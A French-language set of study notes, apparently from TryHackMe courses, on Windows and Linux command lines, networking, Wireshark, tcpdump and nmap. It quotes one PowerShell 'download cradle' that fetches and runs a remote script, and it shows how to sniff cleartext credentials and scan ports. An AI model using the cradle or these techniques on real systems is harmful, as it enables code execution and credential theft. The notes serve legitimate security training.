| `<commande> /?` | Aide et options d'une commande. Réflexe universel Windows (équivalent de `--help` / `man`) |

**Reset de mot de passe AD (PowerShell) :**
```
Set-ADAccountPassword <user> -Reset -NewPassword (Read-Host -AsSecureString -Prompt 'New Password')
```
- **Piège classique :** les droits d'un utilisateur sont chargés à l'**ouverture de session**. Si on lui délègue un droit pendant qu'il est connecté, il doit se **déconnecter/reconnecter**, sinon `Access is denied`.
- **Politique de complexité :** AD refuse les mots de passe faibles (`ADPasswordComplexityException`). Longueur + 3 catégories parmi majuscule/minuscule/chiffre/spécial, et jamais le nom du compte dedans.

**Lire une erreur PowerShell (champ `CategoryInfo`) :**

| Ce que tu vois | Ce que ça veut dire |
|---|---|
| `InvalidArgument` / `ParameterBindingException` | Erreur de **syntaxe** : commande mal formée |
| `PermissionDenied` / `UnauthorizedAccessException` / `Access is denied` | Problème de **droits** : pas la permission |
| `InvalidData` / `ADPasswordComplexityException` | La **donnée** fournie viole une règle (ici, mot de passe trop faible) |

> Savoir lire le type d'erreur, c'est savoir où chercher. Une erreur de syntaxe ne se règle pas comme une erreur de droits.

**BitLocker sans TPM :** le TPM est une puce qui stocke la clé de chiffrement BitLocker. Sans TPM 1.2+, la **startup key** (clé de démarrage) est mise sur un **lecteur USB amovible**.

**Astuce transverse :** `Ctrl+F` dans le navigateur pour retrouver un mot dans le texte d'une room.

---

### Ligne de commande : cmd, PowerShell, shell Linux (Command Line, module 4)

**Windows cmd, commandes en plus** (en complément des commandes cmd de base vues dans la section Windows) :

| Commande | Ce qu'elle fait | Exemple complet |
|---|---|---|
| `copy` / `xcopy` | Copier des fichiers (`xcopy` pour des dossiers entiers) | `copy notes.txt C:\Temp\` |
| | | `xcopy C:\Data C:\Sauvegarde /E` |
| `move` | Déplacer ou renommer | `move notes.txt C:\Temp\` |
| `del` / `erase` | Supprimer un fichier | `del notes.txt` |
| `md` / `mkdir` | Créer un dossier | `mkdir C:\Temp\outils` |
| `rd` / `rmdir` | Supprimer un dossier (`/S` pour le contenu) | `rmdir /S C:\Temp\outils` |
| `ren` | Renommer | `ren ancien.txt nouveau.txt` |
| `tree` | Afficher l'arborescence | `tree C:\Users /F` |
| `hostname` | Nom de la machine | `hostname` |
| `ping` | Tester si une machine répond | `ping 10.10.10.10` |
| `tracert` | Voir les routeurs traversés jusqu'à une cible | `tracert google.com` |
| `nslookup` | Résoudre un nom de domaine en IP | `nslookup google.com` |
| `netstat -ano` | Connexions actives et ports en écoute, avec le PID | `netstat -ano` |
| `tasklist` | Liste les processus | `tasklist` |
| | Filtrer par nom | `tasklist /FI "IMAGENAME eq chrome.exe"` |
| `taskkill` | Tuer un processus par son PID (`/F` = forcer) | `taskkill /PID 1337 /F` |
| `shutdown` | Redémarrer (`/r`) ou éteindre (`/s`), `/t 0` = tout de suite | `shutdown /r /t 0` |
| `sfc /scannow` | Vérifier et réparer les fichiers système | `sfc /scannow` |
| `set` | Afficher les variables d'environnement | `set` |
| `arp -a` | Table ARP : les machines vues sur le réseau local | `arp -a` |
| `route print` | Table de routage de la machine | `route print` |

> En cyber : la reconnaissance réseau sur une cible Windows se fait avec cette séquence :
> ```
> netstat -ano
> ```
> ```
> arp -a
> ```
> ```
> route print
> ```
> `netstat -ano` montre les ports ouverts **et** le PID du processus derrière, ce que `tasklist` permet ensuite d'identifier. `arp -a` révèle les autres machines du réseau local, premières cibles d'un mouvement latéral.

**Windows PowerShell** (bien plus puissant que cmd)

PowerShell manipule des **objets** (pas juste du texte) et ses commandes suivent le format **Verbe-Nom** (ex : `Get-Process`, `Stop-Service`). Beaucoup ont des **alias** courts, parfois identiques à Linux.

| Cmdlet (alias) | Équivalent Linux | Exemple complet |
|---|---|---|
| `Get-ChildItem` (`ls`, `dir`, `gci`) | `ls` | `Get-ChildItem C:\Users` |
| | | `Get-ChildItem -Path C:\ -Recurse -Filter *.txt` |
| `Set-Location` (`cd`) | `cd` | `Set-Location C:\Windows` |
| `Get-Content` (`cat`, `gc`) | `cat` | `Get-Content notes.txt` |
| | `tail -n 20` | `Get-Content journal.log -Tail 20` |
| `Copy-Item` (`cp`) | `cp` | `Copy-Item notes.txt -Destination C:\Temp\` |
| `Move-Item` (`mv`) | `mv` | `Move-Item notes.txt C:\Temp\` |
| `Remove-Item` (`rm`) | `rm` | `Remove-Item notes.txt` |
| | `rm -rf` | `Remove-Item C:\Temp\vieux -Recurse -Force` |
| `New-Item` | `touch` / `mkdir` | `New-Item -ItemType File notes.txt` |
| | | `New-Item -ItemType Directory outils` |
| `Get-Process` (`ps`) | `ps` | `Get-Process` |
| | | `Get-Process -Name chrome` |
| `Stop-Process` | `kill` | `Stop-Process -Id 1337 -Force` |
| `Get-Service` | - | `Get-Service` |
| | | `Get-Service -Name ssh` |
| `Select-String` | `grep` | `Select-String -Path *.log -Pattern "password"` |
| `Get-Help` | `man` | `Get-Help Get-Process -Examples` |
| `Get-Command` | - | `Get-Command *process*` |

> **La règle de syntaxe PowerShell :** les paramètres s'écrivent avec **un seul tiret et un mot entier** (`-Path`, `-Recurse`, `-Force`), pas avec une lettre comme sous Linux. Et comme partout, **la valeur suit immédiatement son paramètre**.

**Le pipe PowerShell fait passer des OBJETS, pas du texte.** C'est la différence majeure avec Linux, et c'est ce qui le rend puissant :

```
Get-Process | Where-Object {$_.CPU -gt 100}
```
Liste les processus, puis ne garde que ceux qui ont consommé plus de 100 secondes de CPU. `$_` désigne "l'élément en cours de traitement".

```
Get-Process | Sort-Object CPU -Descending | Select-Object -First 5
```
Les 5 processus qui consomment le plus. Trois cmdlets enchaînées, chacune travaillant sur le résultat de la précédente.

```
Get-Service | Where-Object {$_.Status -eq "Running"}
```
Uniquement les services en cours d'exécution.

> **Le réflexe qui débloque tout :** `Get-Help <cmdlet> -Examples` affiche des commandes réelles prêtes à copier, directement dans le terminal. C'est le grimoire intégré de PowerShell.

> En cyber (très important) : **PowerShell est l'outil offensif n°1 sur Windows.** Les attaquants s'en servent pour télécharger et exécuter du code en mémoire (fileless), contourner les défenses et énumérer l'AD. Exemple à connaître, le "download cradle" : `IEX (New-Object Net.WebClient).DownloadString('http://ip/script.ps1')`. Côté défense, PowerShell est surveillé et journalisé de près.

**Shell Linux, compléments (variables et scripting)**

| Élément | Exemple |
|---|---|
| Définir une variable | `nom="Abdoulaye"` |
| Utiliser une variable | `echo $nom` |
| Variable d'environnement | `export PATH=$PATH:/opt/outils` |
| Historique des commandes | `history` |
| Rendre un script exécutable | `chmod +x script.sh` puis `./script.sh` |
| Première ligne d'un script bash | `#!/bin/bash` |

**Types de shells Linux :** le shell est le programme qui interprète tes commandes. Les principaux : **bash** (le plus répandu), **sh** (le shell de base, minimaliste), **zsh** (moderne, très configurable), **fish**, **csh/tcsh**. Pour voir lequel tu utilises : `echo $SHELL`.

**Exemple de script (Hello World) :**
```
#!/bin/bash
echo 'Hello World'
```
On l'enregistre (ex : `hello.sh`), on le rend exécutable (`chmod +x hello.sh`), puis on le lance (`./hello.sh`). Un script, c'est simplement une suite de commandes exécutées automatiquement.

---

### Networking / Réseau (module 5)

**Concepts de base :**

| Terme | Définition |
|---|---|
| Adresse IP | L'adresse logique d'une machine sur un réseau (ex : 10.10.10.5). IPv4 = 4 nombres de 0 à 255 |
| Adresse MAC | L'adresse physique unique d'une carte réseau. Ne change pas |
| Réseau local (LAN) | Un réseau limité (maison, bureau) |
| Passerelle (gateway) | La porte de sortie du réseau local vers l'extérieur (souvent le routeur) |
| Sous-réseau (subnet) | Une découpe d'un réseau. Le masque (ex : `/24`) définit sa taille |

**Le modèle OSI (7 couches)** : le découpage standard d'une communication réseau, du câble jusqu'à l'application.

| # | Couche | Rôle | Exemple |
|---|---|---|---|
| 7 | Application | Ce que l'utilisateur voit | HTTP, DNS, FTP |
| 6 | Présentation | Format, chiffrement | TLS, encodage |
| 5 | Session | Ouvre et maintient la connexion | - |
| 4 | Transport | Fiabilité, ports | TCP, UDP |
| 3 | Réseau | Adressage et routage | IP, ICMP |
| 2 | Liaison | Adresses physiques | Ethernet, ARP, MAC |
| 1 | Physique | Le câble, les signaux | Câble, Wi-Fi |

> Le modèle **TCP/IP** est une version simplifiée en 4 couches (Application, Transport, Internet, Accès réseau).

**TCP vs UDP (couche transport) :**
- **TCP** : fiable, avec connexion (poignée de main en 3 temps), garantit l'ordre et la livraison. Web, email, fichiers.
- **UDP** : rapide, sans connexion, sans garantie. Streaming, voix, DNS, jeux.

**Encapsulation :** quand une donnée descend les couches OSI, chaque couche lui ajoute son propre en-tête (header). L'application produit la donnée, TCP/UDP ajoute l'en-tête transport (les ports), IP ajoute l'en-tête réseau (les adresses IP), la couche liaison ajoute l'en-tête Ethernet (les adresses MAC). À l'arrivée, le processus inverse (décapsulation) retire les en-têtes un par un. Image : des enveloppes emboîtées les unes dans les autres.

**Telnet :** vieux protocole (port 23) pour se connecter à une machine à distance, mais **en clair** (non chiffré). À proscrire, remplacé par SSH. En pentest, un port 23 ouvert est une aubaine : les identifiants qui transitent peuvent être capturés (sniffés).

**Protocoles cœur et leurs ports (Core Protocols) :**

| Protocole | Port | Rôle |
|---|---|---|
| FTP | 21 | Transfert de fichiers (en clair) |
| SSH | 22 | Connexion distante chiffrée (Linux) |
| Telnet | 23 | Connexion distante EN CLAIR (à éviter) |
| SMTP | 25 | Envoi d'emails |
| DNS | 53 | Résolution de noms (nom vers IP), en TCP et UDP |
| HTTP | 80 | Le web (en clair) |
| POP3 | 110 | Récupération d'emails |
| IMAP | 143 | Consultation d'emails |
| SMB | 445 | Partage de fichiers Windows |
| RDP | 3389 | Bureau à distance Windows |

**WHOIS :** un service pour interroger les informations d'enregistrement d'un nom de domaine (propriétaire, dates de création/expiration, serveurs DNS). En reconnaissance, `whois cible.com` révèle des infos utiles sur une cible avant même de l'attaquer.

**Protocoles sécurisés (Secure Protocols)** : la version chiffrée des précédents, grâce à **TLS/SSL**.

| Protocole | Port | Version sécurisée de |
|---|---|---|
| HTTPS | 443 | HTTP (web chiffré via TLS) |
| SFTP / FTPS | 22 / 990 | FTP (transfert chiffré) |
| SMTPS | 465 ou 587 | SMTP (envoi d'email chiffré) |
| IMAPS | 993 | IMAP |
| POP3S | 995 | POP3 |

> **TLS/SSL** : le protocole qui chiffre la communication (le "S" de HTTPS). Il assure la confidentialité (personne ne lit) et l'authenticité (le serveur est bien celui qu'il prétend, via un certificat).

**VPN (Virtual Private Network) :** crée un **tunnel chiffré** entre ta machine et un réseau distant, comme si tu y étais physiquement connecté. `PPTP` est un ancien protocole VPN (aujourd'hui peu sûr). En cyber : c'est exactement ce que fait le VPN OpenVPN de TryHackMe pour te placer sur le réseau des machines cibles.

**Autres briques (Networking Essentials) :**
- **DHCP** : attribue automatiquement une adresse IP à une machine qui rejoint le réseau.
- **ARP** : associe une adresse IP à une adresse MAC sur le réseau local.
- **NAT** : permet à plusieurs machines d'un réseau privé de partager une seule IP publique.
- **ICMP** : le protocole des messages de contrôle et d'erreur du réseau. C'est lui qu'utilisent `ping` (tester si une machine répond) et `traceroute` (voir le chemin). L'outil de base du dépannage réseau.
- **Routing (routage)** : le processus par lequel les routeurs choisissent le meilleur chemin pour acheminer un paquet de réseau en réseau jusqu'à sa destination.
- **DNS** : traduit un nom de domaine (`google.com`) en adresse IP.
- **Routeur** : relie des réseaux différents et dirige le trafic. **Switch** : relie les machines d'un même réseau local.

> **En cyber (fondamental) :** tout le pentest réseau part de là. `nmap` scanne les **ports** pour trouver les services ouverts ; chaque port ouvert = une porte potentielle. Les protocoles **en clair** (HTTP, FTP, Telnet, SMTP) laissent voir identifiants et données à quiconque écoute le réseau (sniffing avec Wireshark), d'où leurs versions sécurisées (HTTPS, SSH, SFTP). Connaître les ports par cœur (22, 80, 443, 445, 3389...) fait gagner un temps fou.

---

### Wireshark (analyse et déchiffrement de trafic)

> Analyseur de paquets open-source et multiplateforme. Capture le trafic en direct ou ouvre des captures existantes (`.pcap` / `.pcapng`).

**Ce qu'il est, ce qu'il n'est pas.** Wireshark **n'est pas un IDS** (système de détection d'intrusion) : il ne décide rien, il n'alerte pas, et **il ne modifie jamais les paquets, il les lit**. Il montre, c'est l'analyste qui trouve. Toute la détection repose sur ta connaissance des protocoles, pas sur l'outil.

**Trois usages principaux :** dépanner un réseau (congestion, points de panne), repérer des anomalies de sécurité (hôtes inconnus, ports anormaux, trafic suspect), apprendre le détail des protocoles.

---

#### Interface : les 5 zones

| Zone | Rôle |
|---|---|
| **Toolbar** | Menus et raccourcis : capture, filtrage, tri, export, fusion |
| **Display Filter Bar** | La barre de requête et de filtrage. C'est là qu'on passe 80 % du temps |
| **Recent Files** | Fichiers récemment analysés, double-clic pour recharger |
| **Capture Filter / Interfaces** | Points de capture disponibles (`lo`, `eth0`, `ens33`) et filtres de capture |
| **Status Bar** | État de l'outil, profil, nombre de paquets total et affichés |

#### Les 3 panneaux (une fois un fichier chargé)

| Panneau | Contenu |
|---|---|
| **Packet List** | Une ligne par paquet : source, destination, protocole, résumé. On clique ici pour choisir |
| **Packet Details** | Décomposition du paquet sélectionné, couche par couche. **Le panneau qui compte** |
| **Packet Bytes** | Le paquet en hexadécimal et ASCII. Cliquer dans Details surligne les octets correspondants |

**Coloration :** Wireshark colore les paquets selon des règles pour repérer protocoles et anomalies d'un coup d'oeil.
- **Permanente** (sauvée dans le profil) : `View > Coloring Rules`, ou clic droit.
- **Temporaire** (perdue à la fermeture) : `View > Colorize Conversation`.
- `Colorize Packet List` active ou désactive tout.

**Capture en direct :** bouton **bleu** (aileron de requin) = démarrer, **rouge** = arrêter, **vert** = redémarrer.

---

#### Manipuler les fichiers de capture

**Charger :** menu `File`, glisser-déposer, ou double-clic sur le fichier.

**Fusionner deux captures :** `File > Merge`. Wireshark affiche le nombre de paquets du second fichier avant fusion. **Penser à sauvegarder le fichier fusionné avant de travailler dessus**, sinon le travail est perdu.

**Propriétés du fichier :** `Statistics > Capture File Properties`, ou l'icône pcap en bas à gauche. Donne le **hash du fichier (SHA256, MD5)**, l'heure de capture, les **commentaires de capture**, l'interface utilisée, et le **nombre total de paquets**.

> **En cyber :** le hash sert à prouver l'intégrité d'une pièce dans une investigation. Quand on manipule plusieurs captures, c'est aussi ce qui permet de les identifier sans se tromper.

---

#### Dissection : les 7 couches d'un paquet

Wireshark décode le paquet en le découpant selon le modèle OSI. C'est ce qu'on lit dans le panneau **Packet Details**.

| Niveau affiché | Couche OSI | Ce qu'on y trouve |
|---|---|---|
| **Frame** | 1, Physique | Numéro de trame, taille, **date et heure d'arrivée** |
| **Source [MAC]** | 2, Liaison | Adresses MAC source et destination |
| **Source [IP]** | 3, Réseau | Adresses IP source et destination, **TTL** |
| **Protocol (TCP/UDP)** | 4, Transport | Ports source et destination, drapeaux, **taille du payload TCP** |
| **Protocol Errors** | 4 (suite) | Segments TCP à réassembler |
| **Application Protocol** | 5, Application | HTTP, FTP, SMB... en-têtes, codes de réponse, **e-tag** |
| **Application Data** | 5 (suite) | Les données réelles : HTML, XML, fichiers transférés |

> **La règle de lecture :** on descend de la couche 1 vers la couche 5 quand on cherche "qui parle à qui", et on remonte de la 5 vers la 1 quand on cherche "qu'est-ce qui a été échangé".

---

#### Naviguer dans une grosse capture

**Aller à un paquet :** menu `Go`, ou la barre d'outils. Chaque paquet a un numéro unique, ce qui permet de revenir précisément à un point d'intérêt.

**Chercher (`Ctrl+F`) : deux réglages, et c'est là que tout le monde se trompe.**

1. **OÙ chercher** : `Packet list` / **`Packet details`** / `Packet bytes`
2. **TYPE de recherche** : `Display filter`, `Hex`, **`String`**, `Regex`

> **Le piège :** si l'information est dans Packet Details et que tu cherches dans Packet List, Wireshark ne trouvera rien **même si l'information existe**. Toujours vérifier le panneau ciblé avant de conclure à l'absence.
> Pour du trafic **déchiffré**, chercher dans **Packet details**, pas dans Packet bytes qui contient les octets bruts encore chiffrés.
> Les recherches sont **insensibles à la casse** par défaut, un bouton radio permet de l'activer.

**Marquer un paquet :** `Edit` ou clic droit. Le paquet passe en **noir** quelle que soit sa couleur d'origine. **Les marques sont perdues à la fermeture du fichier.**

**Commenter un paquet :** `Edit` ou clic droit. Contrairement aux marques, **les commentaires restent dans le fichier** jusqu'à suppression. C'est le bon outil pour passer une piste à un collègue ou se laisser une note.

---

#### Extraire du contenu

**Exporter des paquets :** menu `File`. Permet d'isoler une sélection et de ne partager que le périmètre pertinent, sans le bruit.

**Exporter des objets (fichiers transférés) :** `File > Export Objects`. Wireshark reconstruit les fichiers qui ont transité sur le réseau. Disponible uniquement pour **DICOM, HTTP, IMF, SMB et TFTP**.

> **En cyber :** c'est comme ça qu'on récupère un malware téléchargé, un document exfiltré ou un fichier texte caché dans une capture. Réflexe à avoir systématiquement sur une capture inconnue.

**Format d'affichage de l'heure :** `View > Time Display Format`. Par défaut Wireshark affiche "secondes depuis le début de la capture", ce qui est illisible pour corréler avec autre chose. **Passer en UTC** est la pratique courante.

---

#### Expert Info : les anomalies pré-repérées

`Analyse > Expert Information`, ou la pastille en bas à gauche de la barre d'état. Wireshark signale des états de protocole potentiellement anormaux.

| Sévérité | Couleur | Signification |
|---|---|---|
| **Chat** | Bleu | Déroulement normal |
| **Note** | Cyan | Événement notable, ex. code d'erreur applicatif |
| **Warn** | Jaune | Avertissement, code d'erreur inhabituel |
| **Error** | Rouge | Problème réel, paquet malformé |

**Groupes fréquents :** `Checksum` (erreurs de somme de contrôle), `Comment` (présence d'un commentaire), `Deprecated` (protocole obsolète), `Malformed` (paquet malformé).

> **Attention :** ce sont des **suggestions**, pas des verdicts. Faux positifs et faux négatifs existent. C'est un point de départ d'enquête, pas une conclusion.

---

#### Filtrer : la règle d'or

> **"If you can click on it, you can filter and copy it."** Presque tout se fait au clic droit, sans écrire une seule requête.

| Action (clic droit ou menu `Analyse`) | Effet |
|---|---|
| **Apply as Filter** | Filtre immédiatement sur la valeur cliquée |
| **Prepare as Filter** | Écrit la requête dans la barre **sans l'exécuter**. Permet de la combiner avec `and` / `or` avant de valider |
| **Conversation Filter** | Affiche **tous** les paquets liés (mêmes IP et ports), pas juste la valeur cliquée |
| **Colorize Conversation** | Surligne la conversation **sans** masquer le reste des paquets |
| **Apply as Column** | Ajoute la valeur comme colonne dans Packet List. Idéal pour comparer un champ sur toute la capture |
| **Follow > TCP / UDP / HTTP Stream** | Reconstitue l'échange complet au niveau applicatif |

**Follow Stream :** serveur en **bleu**, client en **rouge**. Wireshark applique automatiquement le filtre correspondant. **Penser au bouton X à droite de la barre de filtre** pour revenir à la capture complète, sinon on croit avoir perdu des paquets.

**Filtres d'affichage** (barre du haut) :

| Filtre | Effet |
|---|---|
| `http` / `dns` / `tls` / `arp` / `dhcp` / `ftp` / `smtp` | ne garder qu'un protocole (juste son nom) |
| `ip.addr == 10.10.10.10` | trafic vers/depuis une IP |
| `tcp.port == 80` / `udp.port == 53` | trafic sur un port |
| `http2.headers.method == "POST"` | isoler les requêtes POST |
| `http2 contains "pass"` | paquets dont le contenu (déchiffré) contient un texte |

> Le nombre de paquets **total** et **affichés** est toujours visible dans la barre d'état. C'est le contrôle immédiat de l'effet d'un filtre.

**Capture filter vs display filter :** le **capture filter** décide ce qui est **enregistré** (irréversible, ce qui n'est pas capturé est perdu). Le **display filter** décide ce qui est **affiché** (réversible, rien n'est perdu). En analyse, on utilise presque toujours le display filter.

---

#### Déchiffrer du HTTPS/TLS (il faut la clé de session)

1. Le client doit logger ses clés. Ex : lancer le navigateur avec `chromium --ssl-key-log-file=~/ssl-key.log`.
2. Dans Wireshark : clic droit sur un paquet TLS > **Protocol Preferences** > **Transport Layer Security** > ouvrir les préférences TLS.
3. Champ **(Pre)-Master-Secret log filename** > **Browse** > sélectionner le fichier de clés > **OK**.
4. Tout le TLS devient lisible.

---

#### Pièges appris à la dure

- Un champ mot de passe ne s'appelle pas toujours `password` (vu `pass` chez Facebook). Cherche large.
- Les valeurs de formulaire sont **URL-encodées** : `%40`=`@`, `%7B`=`{`, `%7D`=`}`. Décode pour lire la vraie valeur.
- Sans la clé, le HTTPS est illisible (c'est le but). Ce qui fuite quand même dans le handshake en clair : le domaine (**SNI**) et le protocole applicatif (**ALPN**, ex `h2`).
- **Ctrl+F ne trouve rien ?** Vérifie le panneau ciblé avant de conclure. C'est presque toujours ça.
- **Les paquets marqués disparaissent** à la fermeture du fichier. Pour garder une trace, utiliser un **commentaire**, qui lui persiste.
- **Un filtre appliqué reste appliqué.** Si le nombre de paquets semble avoir chuté sans raison, regarder la barre de filtre avant de paniquer.
- Un fichier fusionné **doit être sauvegardé** avant analyse, sinon tout est à refaire.

---

### Tcpdump (capture réseau en ligne de commande)

**Définition (entretien) :** Tcpdump est un analyseur de paquets en **ligne de commande**. Il capture le trafic qui passe par une interface réseau et l'affiche ou l'enregistre. C'est l'équivalent CLI de Wireshark, de la même famille (bibliothèque **libpcap**, écrite en C, très stable et rapide depuis la fin des années 80).

**Analogie :** si Wireshark est une caméra de surveillance avec grand écran, Tcpdump est le micro-espion discret posé sur le câble. Pas d'interface, juste le flux brut, mais léger et présent sur presque tous les serveurs Linux.

> **En cyber :** Tcpdump est partout sur les serveurs, là où Wireshark (lourd, graphique) n'est pas installé. Capturer et filtrer en CLI, en SSH, sur une machine sans interface, est indispensable pour diagnostiquer ou analyser une intrusion à distance.

#### L'anatomie d'une commande tcpdump

**Tcpdump ne se lit pas comme nmap.** Il a deux parties distinctes : les **options** (avec des tirets) puis une **expression de filtre** écrite en mots, sans tiret, qui va à la fin.

```
sudo  tcpdump  -i eth0 -nn -w capture.pcap   host 10.10.10.10 and port 443
 │       │     └──── les options ────────┘   └──── le filtre, en mots ────┘
 │       └─ la commande
 └─ root obligatoire pour capturer
```

> **Ce qu'il faut retenir :** le filtre (`host`, `port`, `tcp`, `and`...) ne prend **jamais** de tiret et se place **après** les options. C'est la différence structurelle avec nmap, et c'est ce qui déroute au début.
> Techniquement, `-w` placé après le filtre fonctionne aussi. Mais garde l'ordre "options puis filtre", tes commandes resteront lisibles quand tu les relis dans ton historique.

**Trouver le nom de son interface**, indispensable avant tout :
```
ip a
```
Les noms courants : `eth0` (câble), `wlan0` (wifi), `tun0` (VPN, celui de TryHackMe), `lo` (boucle locale), `any` (toutes).

**Capture : quoi écouter, où écrire, combien**

| Option | Ce qu'elle fait | Exemple complet |
|---|---|---|
| `-i` | Écoute sur une interface | `sudo tcpdump -i eth0` |
| `-w` | Enregistre dans un fichier (à ouvrir ensuite dans Wireshark) | `sudo tcpdump -i eth0 -w capture.pcap` |
| `-r` | Lit les paquets depuis un fichier (pas besoin de sudo) | `tcpdump -r capture.pcap` |
| `-c` | Capture N paquets puis s'arrête (sinon Ctrl+C) | `sudo tcpdump -i eth0 -c 100` |
| `-n` | N'affiche pas les noms de domaine (garde les IP, plus rapide) | `sudo tcpdump -i eth0 -n` |
| `-nn` | Ni noms de domaine, ni noms de ports (80 reste 80, pas "http") | `sudo tcpdump -i eth0 -nn` |
| `-v` `-vv` `-vvv` | De plus en plus de détails par paquet | `sudo tcpdump -i eth0 -vv` |

> Capturer demande les droits **root** (`sudo`). Lire un fichier, non.
> **Le réflexe `-nn` :** mets-le presque toujours. Sans lui, tcpdump interroge le DNS pour chaque IP, ce qui ralentit l'affichage **et génère du trafic DNS que tu vas capturer toi-même**. Tu pollues ta propre capture.

**Filtrer la capture (le filtre va à la fin, sans tiret)**

| Filtre | Ce qu'il garde | Exemple complet |
|---|---|---|
| `host IP` | Trafic vers **et** depuis une machine | `sudo tcpdump -i eth0 -nn host 10.10.10.10` |
| `src host IP` | Uniquement ce qui **part** de cette machine | `sudo tcpdump -i eth0 -nn src host 10.10.10.10` |
| `dst host IP` | Uniquement ce qui **arrive** à cette machine | `sudo tcpdump -i eth0 -nn dst host 10.10.10.10` |
| `port N` | Trafic sur un port | `sudo tcpdump -i eth0 -nn port 80` |
| `src port N` / `dst port N` | Le port en précisant le sens | `sudo tcpdump -i eth0 -nn dst port 443` |
| `portrange A-B` | Une plage de ports | `sudo tcpdump -i eth0 -nn portrange 20-25` |
| Un protocole | `ip`, `ip6`, `tcp`, `udp`, `icmp`, `arp` | `sudo tcpdump -i eth0 -nn icmp` |

**Combiner avec `and`, `or`, `not` :**

```
sudo tcpdump -i eth0 -nn host 10.10.10.10 and tcp
```
```
sudo tcpdump -i eth0 -nn port 80 or port 443
```
```
sudo tcpdump -i eth0 -nn not port 22
```

> **Le `not port 22` est un réflexe à prendre.** Si tu es connecté en SSH à la machine sur laquelle tu captures, ta propre session SSH remplit l'écran et t'empêche de voir quoi que ce soit. Tu l'exclus.

**Filtres avancés**

| Filtre | Usage | Exemple complet |
|---|---|---|
| `greater N` / `less N` | Filtrer sur la taille des paquets | `sudo tcpdump -i eth0 -nn greater 1000` |
| `tcp[tcpflags]` | Filtrer sur les flags TCP (`tcp-syn`, `tcp-ack`, `tcp-fin`, `tcp-rst`, `tcp-push`) | `sudo tcpdump -i eth0 -nn "tcp[tcpflags] == tcp-syn"` |

> **Les guillemets sont obligatoires** dès qu'un filtre contient des crochets `[ ]` ou des parenthèses, sinon le shell les interprète avant tcpdump et la commande échoue.
> **En cyber :** filtrer sur `tcp-syn` seul, c'est repérer un **scan de ports** en cours. Beaucoup de SYN vers des ports différents depuis une même source, c'est la signature d'un `nmap -sS`.

**Contrôler l'affichage**

| Option | Affichage | Exemple complet |
|---|---|---|
| `-q` | Court : l'essentiel (IP, ports) | `sudo tcpdump -i eth0 -nn -q` |
| `-e` | Ajoute les adresses MAC (utile pour ARP, DHCP) | `sudo tcpdump -i eth0 -nn -e arp` |
| `-A` | Contenu en **ASCII** (lisible si texte en clair) | `sudo tcpdump -i eth0 -nn -A port 80` |
| `-xx` | Contenu en **hexadécimal** (marche même si chiffré) | `sudo tcpdump -i eth0 -nn -xx port 443` |
| `-X` | Hexadécimal **et** ASCII côte à côte | `sudo tcpdump -i eth0 -nn -X port 80` |

---

#### Recettes tcpdump prêtes à copier

**1. Voir ce qui passe, tout de suite**
```
sudo tcpdump -i eth0 -nn
```

**2. Capturer 500 paquets dans un fichier pour les analyser dans Wireshark**
```
sudo tcpdump -i eth0 -nn -c 500 -w capture.pcap
```

**3. Relire un fichier déjà capturé**
```
tcpdump -r capture.pcap -nn
```

**4. Surveiller les échanges avec une machine précise**
```
sudo tcpdump -i eth0 -nn host 10.10.10.10
```

**5. Lire le contenu du trafic web en clair (identifiants, données de formulaire)**
```
sudo tcpdump -i eth0 -nn -A port 80
```

**6. Capturer sans polluer avec sa propre session SSH**
```
sudo tcpdump -i eth0 -nn not port 22 -w capture.pcap
```

**7. Voir uniquement les pings (diagnostic réseau)**
```
sudo tcpdump -i any -nn icmp
```

**8. Repérer un scan de ports en cours**
```
sudo tcpdump -i eth0 -nn "tcp[tcpflags] == tcp-syn"
```

**9. Compter combien de paquets correspondent à un filtre**
```
tcpdump -r capture.pcap -nn port 443 | wc -l
```

> **Le combo qui revient toujours :** capturer avec tcpdump sur le serveur distant (`-w capture.pcap`), rapatrier le fichier avec `scp`, puis l'analyser confortablement dans Wireshark sur sa propre machine. Tcpdump collecte, Wireshark analyse.

---

### Nmap (scanner réseau)

**Définition (entretien) :** Nmap (**Network Mapper**) est un scanner réseau open source (1997). Il répond à deux questions : **quelles machines sont vivantes** sur un réseau, et **quels services (ports) écoutent** dessus. C'est l'outil de reconnaissance numéro un du pentester.

**Analogie :** Nmap fait le tour du quartier pour voir quelles maisons sont habitées (host discovery), puis teste chaque porte et fenêtre de la maison ciblée pour voir lesquelles sont ouvertes (port scanning), et devine qui y habite (OS et versions).

> **En cyber :** c'est la première étape de tout test d'intrusion, la phase de **reconnaissance / énumération**. Chaque port ouvert est une porte d'entrée potentielle. À lancer en `sudo` pour débloquer toutes les fonctions (sinon Nmap est bridé).

#### L'anatomie d'une commande nmap

```
sudo  nmap  -sS -sV  -p 80,443  -oN rapport.txt  10.10.10.10
 │      │      │        │            │                │
 │      │      │        │            │                └─ LA CIBLE, toujours à la fin
 │      │      │        │            └─ où écrire le rapport
 │      │      │        └─ quels ports (la valeur colle à l'option)
 │      │      └─ le type de scan et les détections
 │      └─ la commande
 └─ les droits root, devant tout
```

> **La réponse à la question qu'on se pose toujours :** `-sV` se met **avant la cible**, comme toutes les options, et sa position par rapport aux autres options n'a **aucune importance**. `nmap -sV -p 80 10.10.10.10` et `nmap -p 80 -sV 10.10.10.10` sont identiques. Le seul élément dont la place est imposée, c'est **la cible, à la fin**.

**Désigner la cible :**

| Forme | Exemple |
|---|---|
| Une machine | `nmap 10.10.10.10` |
| Un nom d'hôte | `nmap example.thm` |
| Une plage | `nmap 192.168.0.1-10` |
| Un sous-réseau entier | `nmap 192.168.0.0/24` |
| Plusieurs cibles | `nmap 10.10.10.10 10.10.10.20` |
| Une liste dans un fichier | `nmap -iL cibles.txt` |

**1. Découverte des hôtes (qui est en ligne)**

| Option | Ce qu'elle fait | Exemple complet |
|---|---|---|
| `-sn` | Ping scan : trouve les machines vivantes SANS scanner les ports (discret) | `sudo nmap -sn 192.168.0.0/24` |
| `-sL` | List scan : liste les cibles sans les scanner du tout | `nmap -sL 192.168.0.0/24` |

> Sur un réseau **local**, Nmap utilise les requêtes **ARP** ; sur un réseau **distant**, il utilise ICMP + quelques paquets TCP.

**2. Scan de ports (qui écoute)**

| Option | Type de scan | Exemple complet |
|---|---|---|
| `-sT` | **Connect scan** : complète le three-way handshake TCP. Bruyant (laisse des logs), dispo sans root | `nmap -sT 10.10.10.10` |
| `-sS` | **SYN scan (furtif)** : envoie juste le SYN, ne finit jamais le handshake. Plus discret, nécessite root | `sudo nmap -sS 10.10.10.10` |
| `-sU` | **UDP scan** (DNS, DHCP, SNMP, VoIP...). Très lent, à limiter aux ports courants | `sudo nmap -sU --top-ports 20 10.10.10.10` |
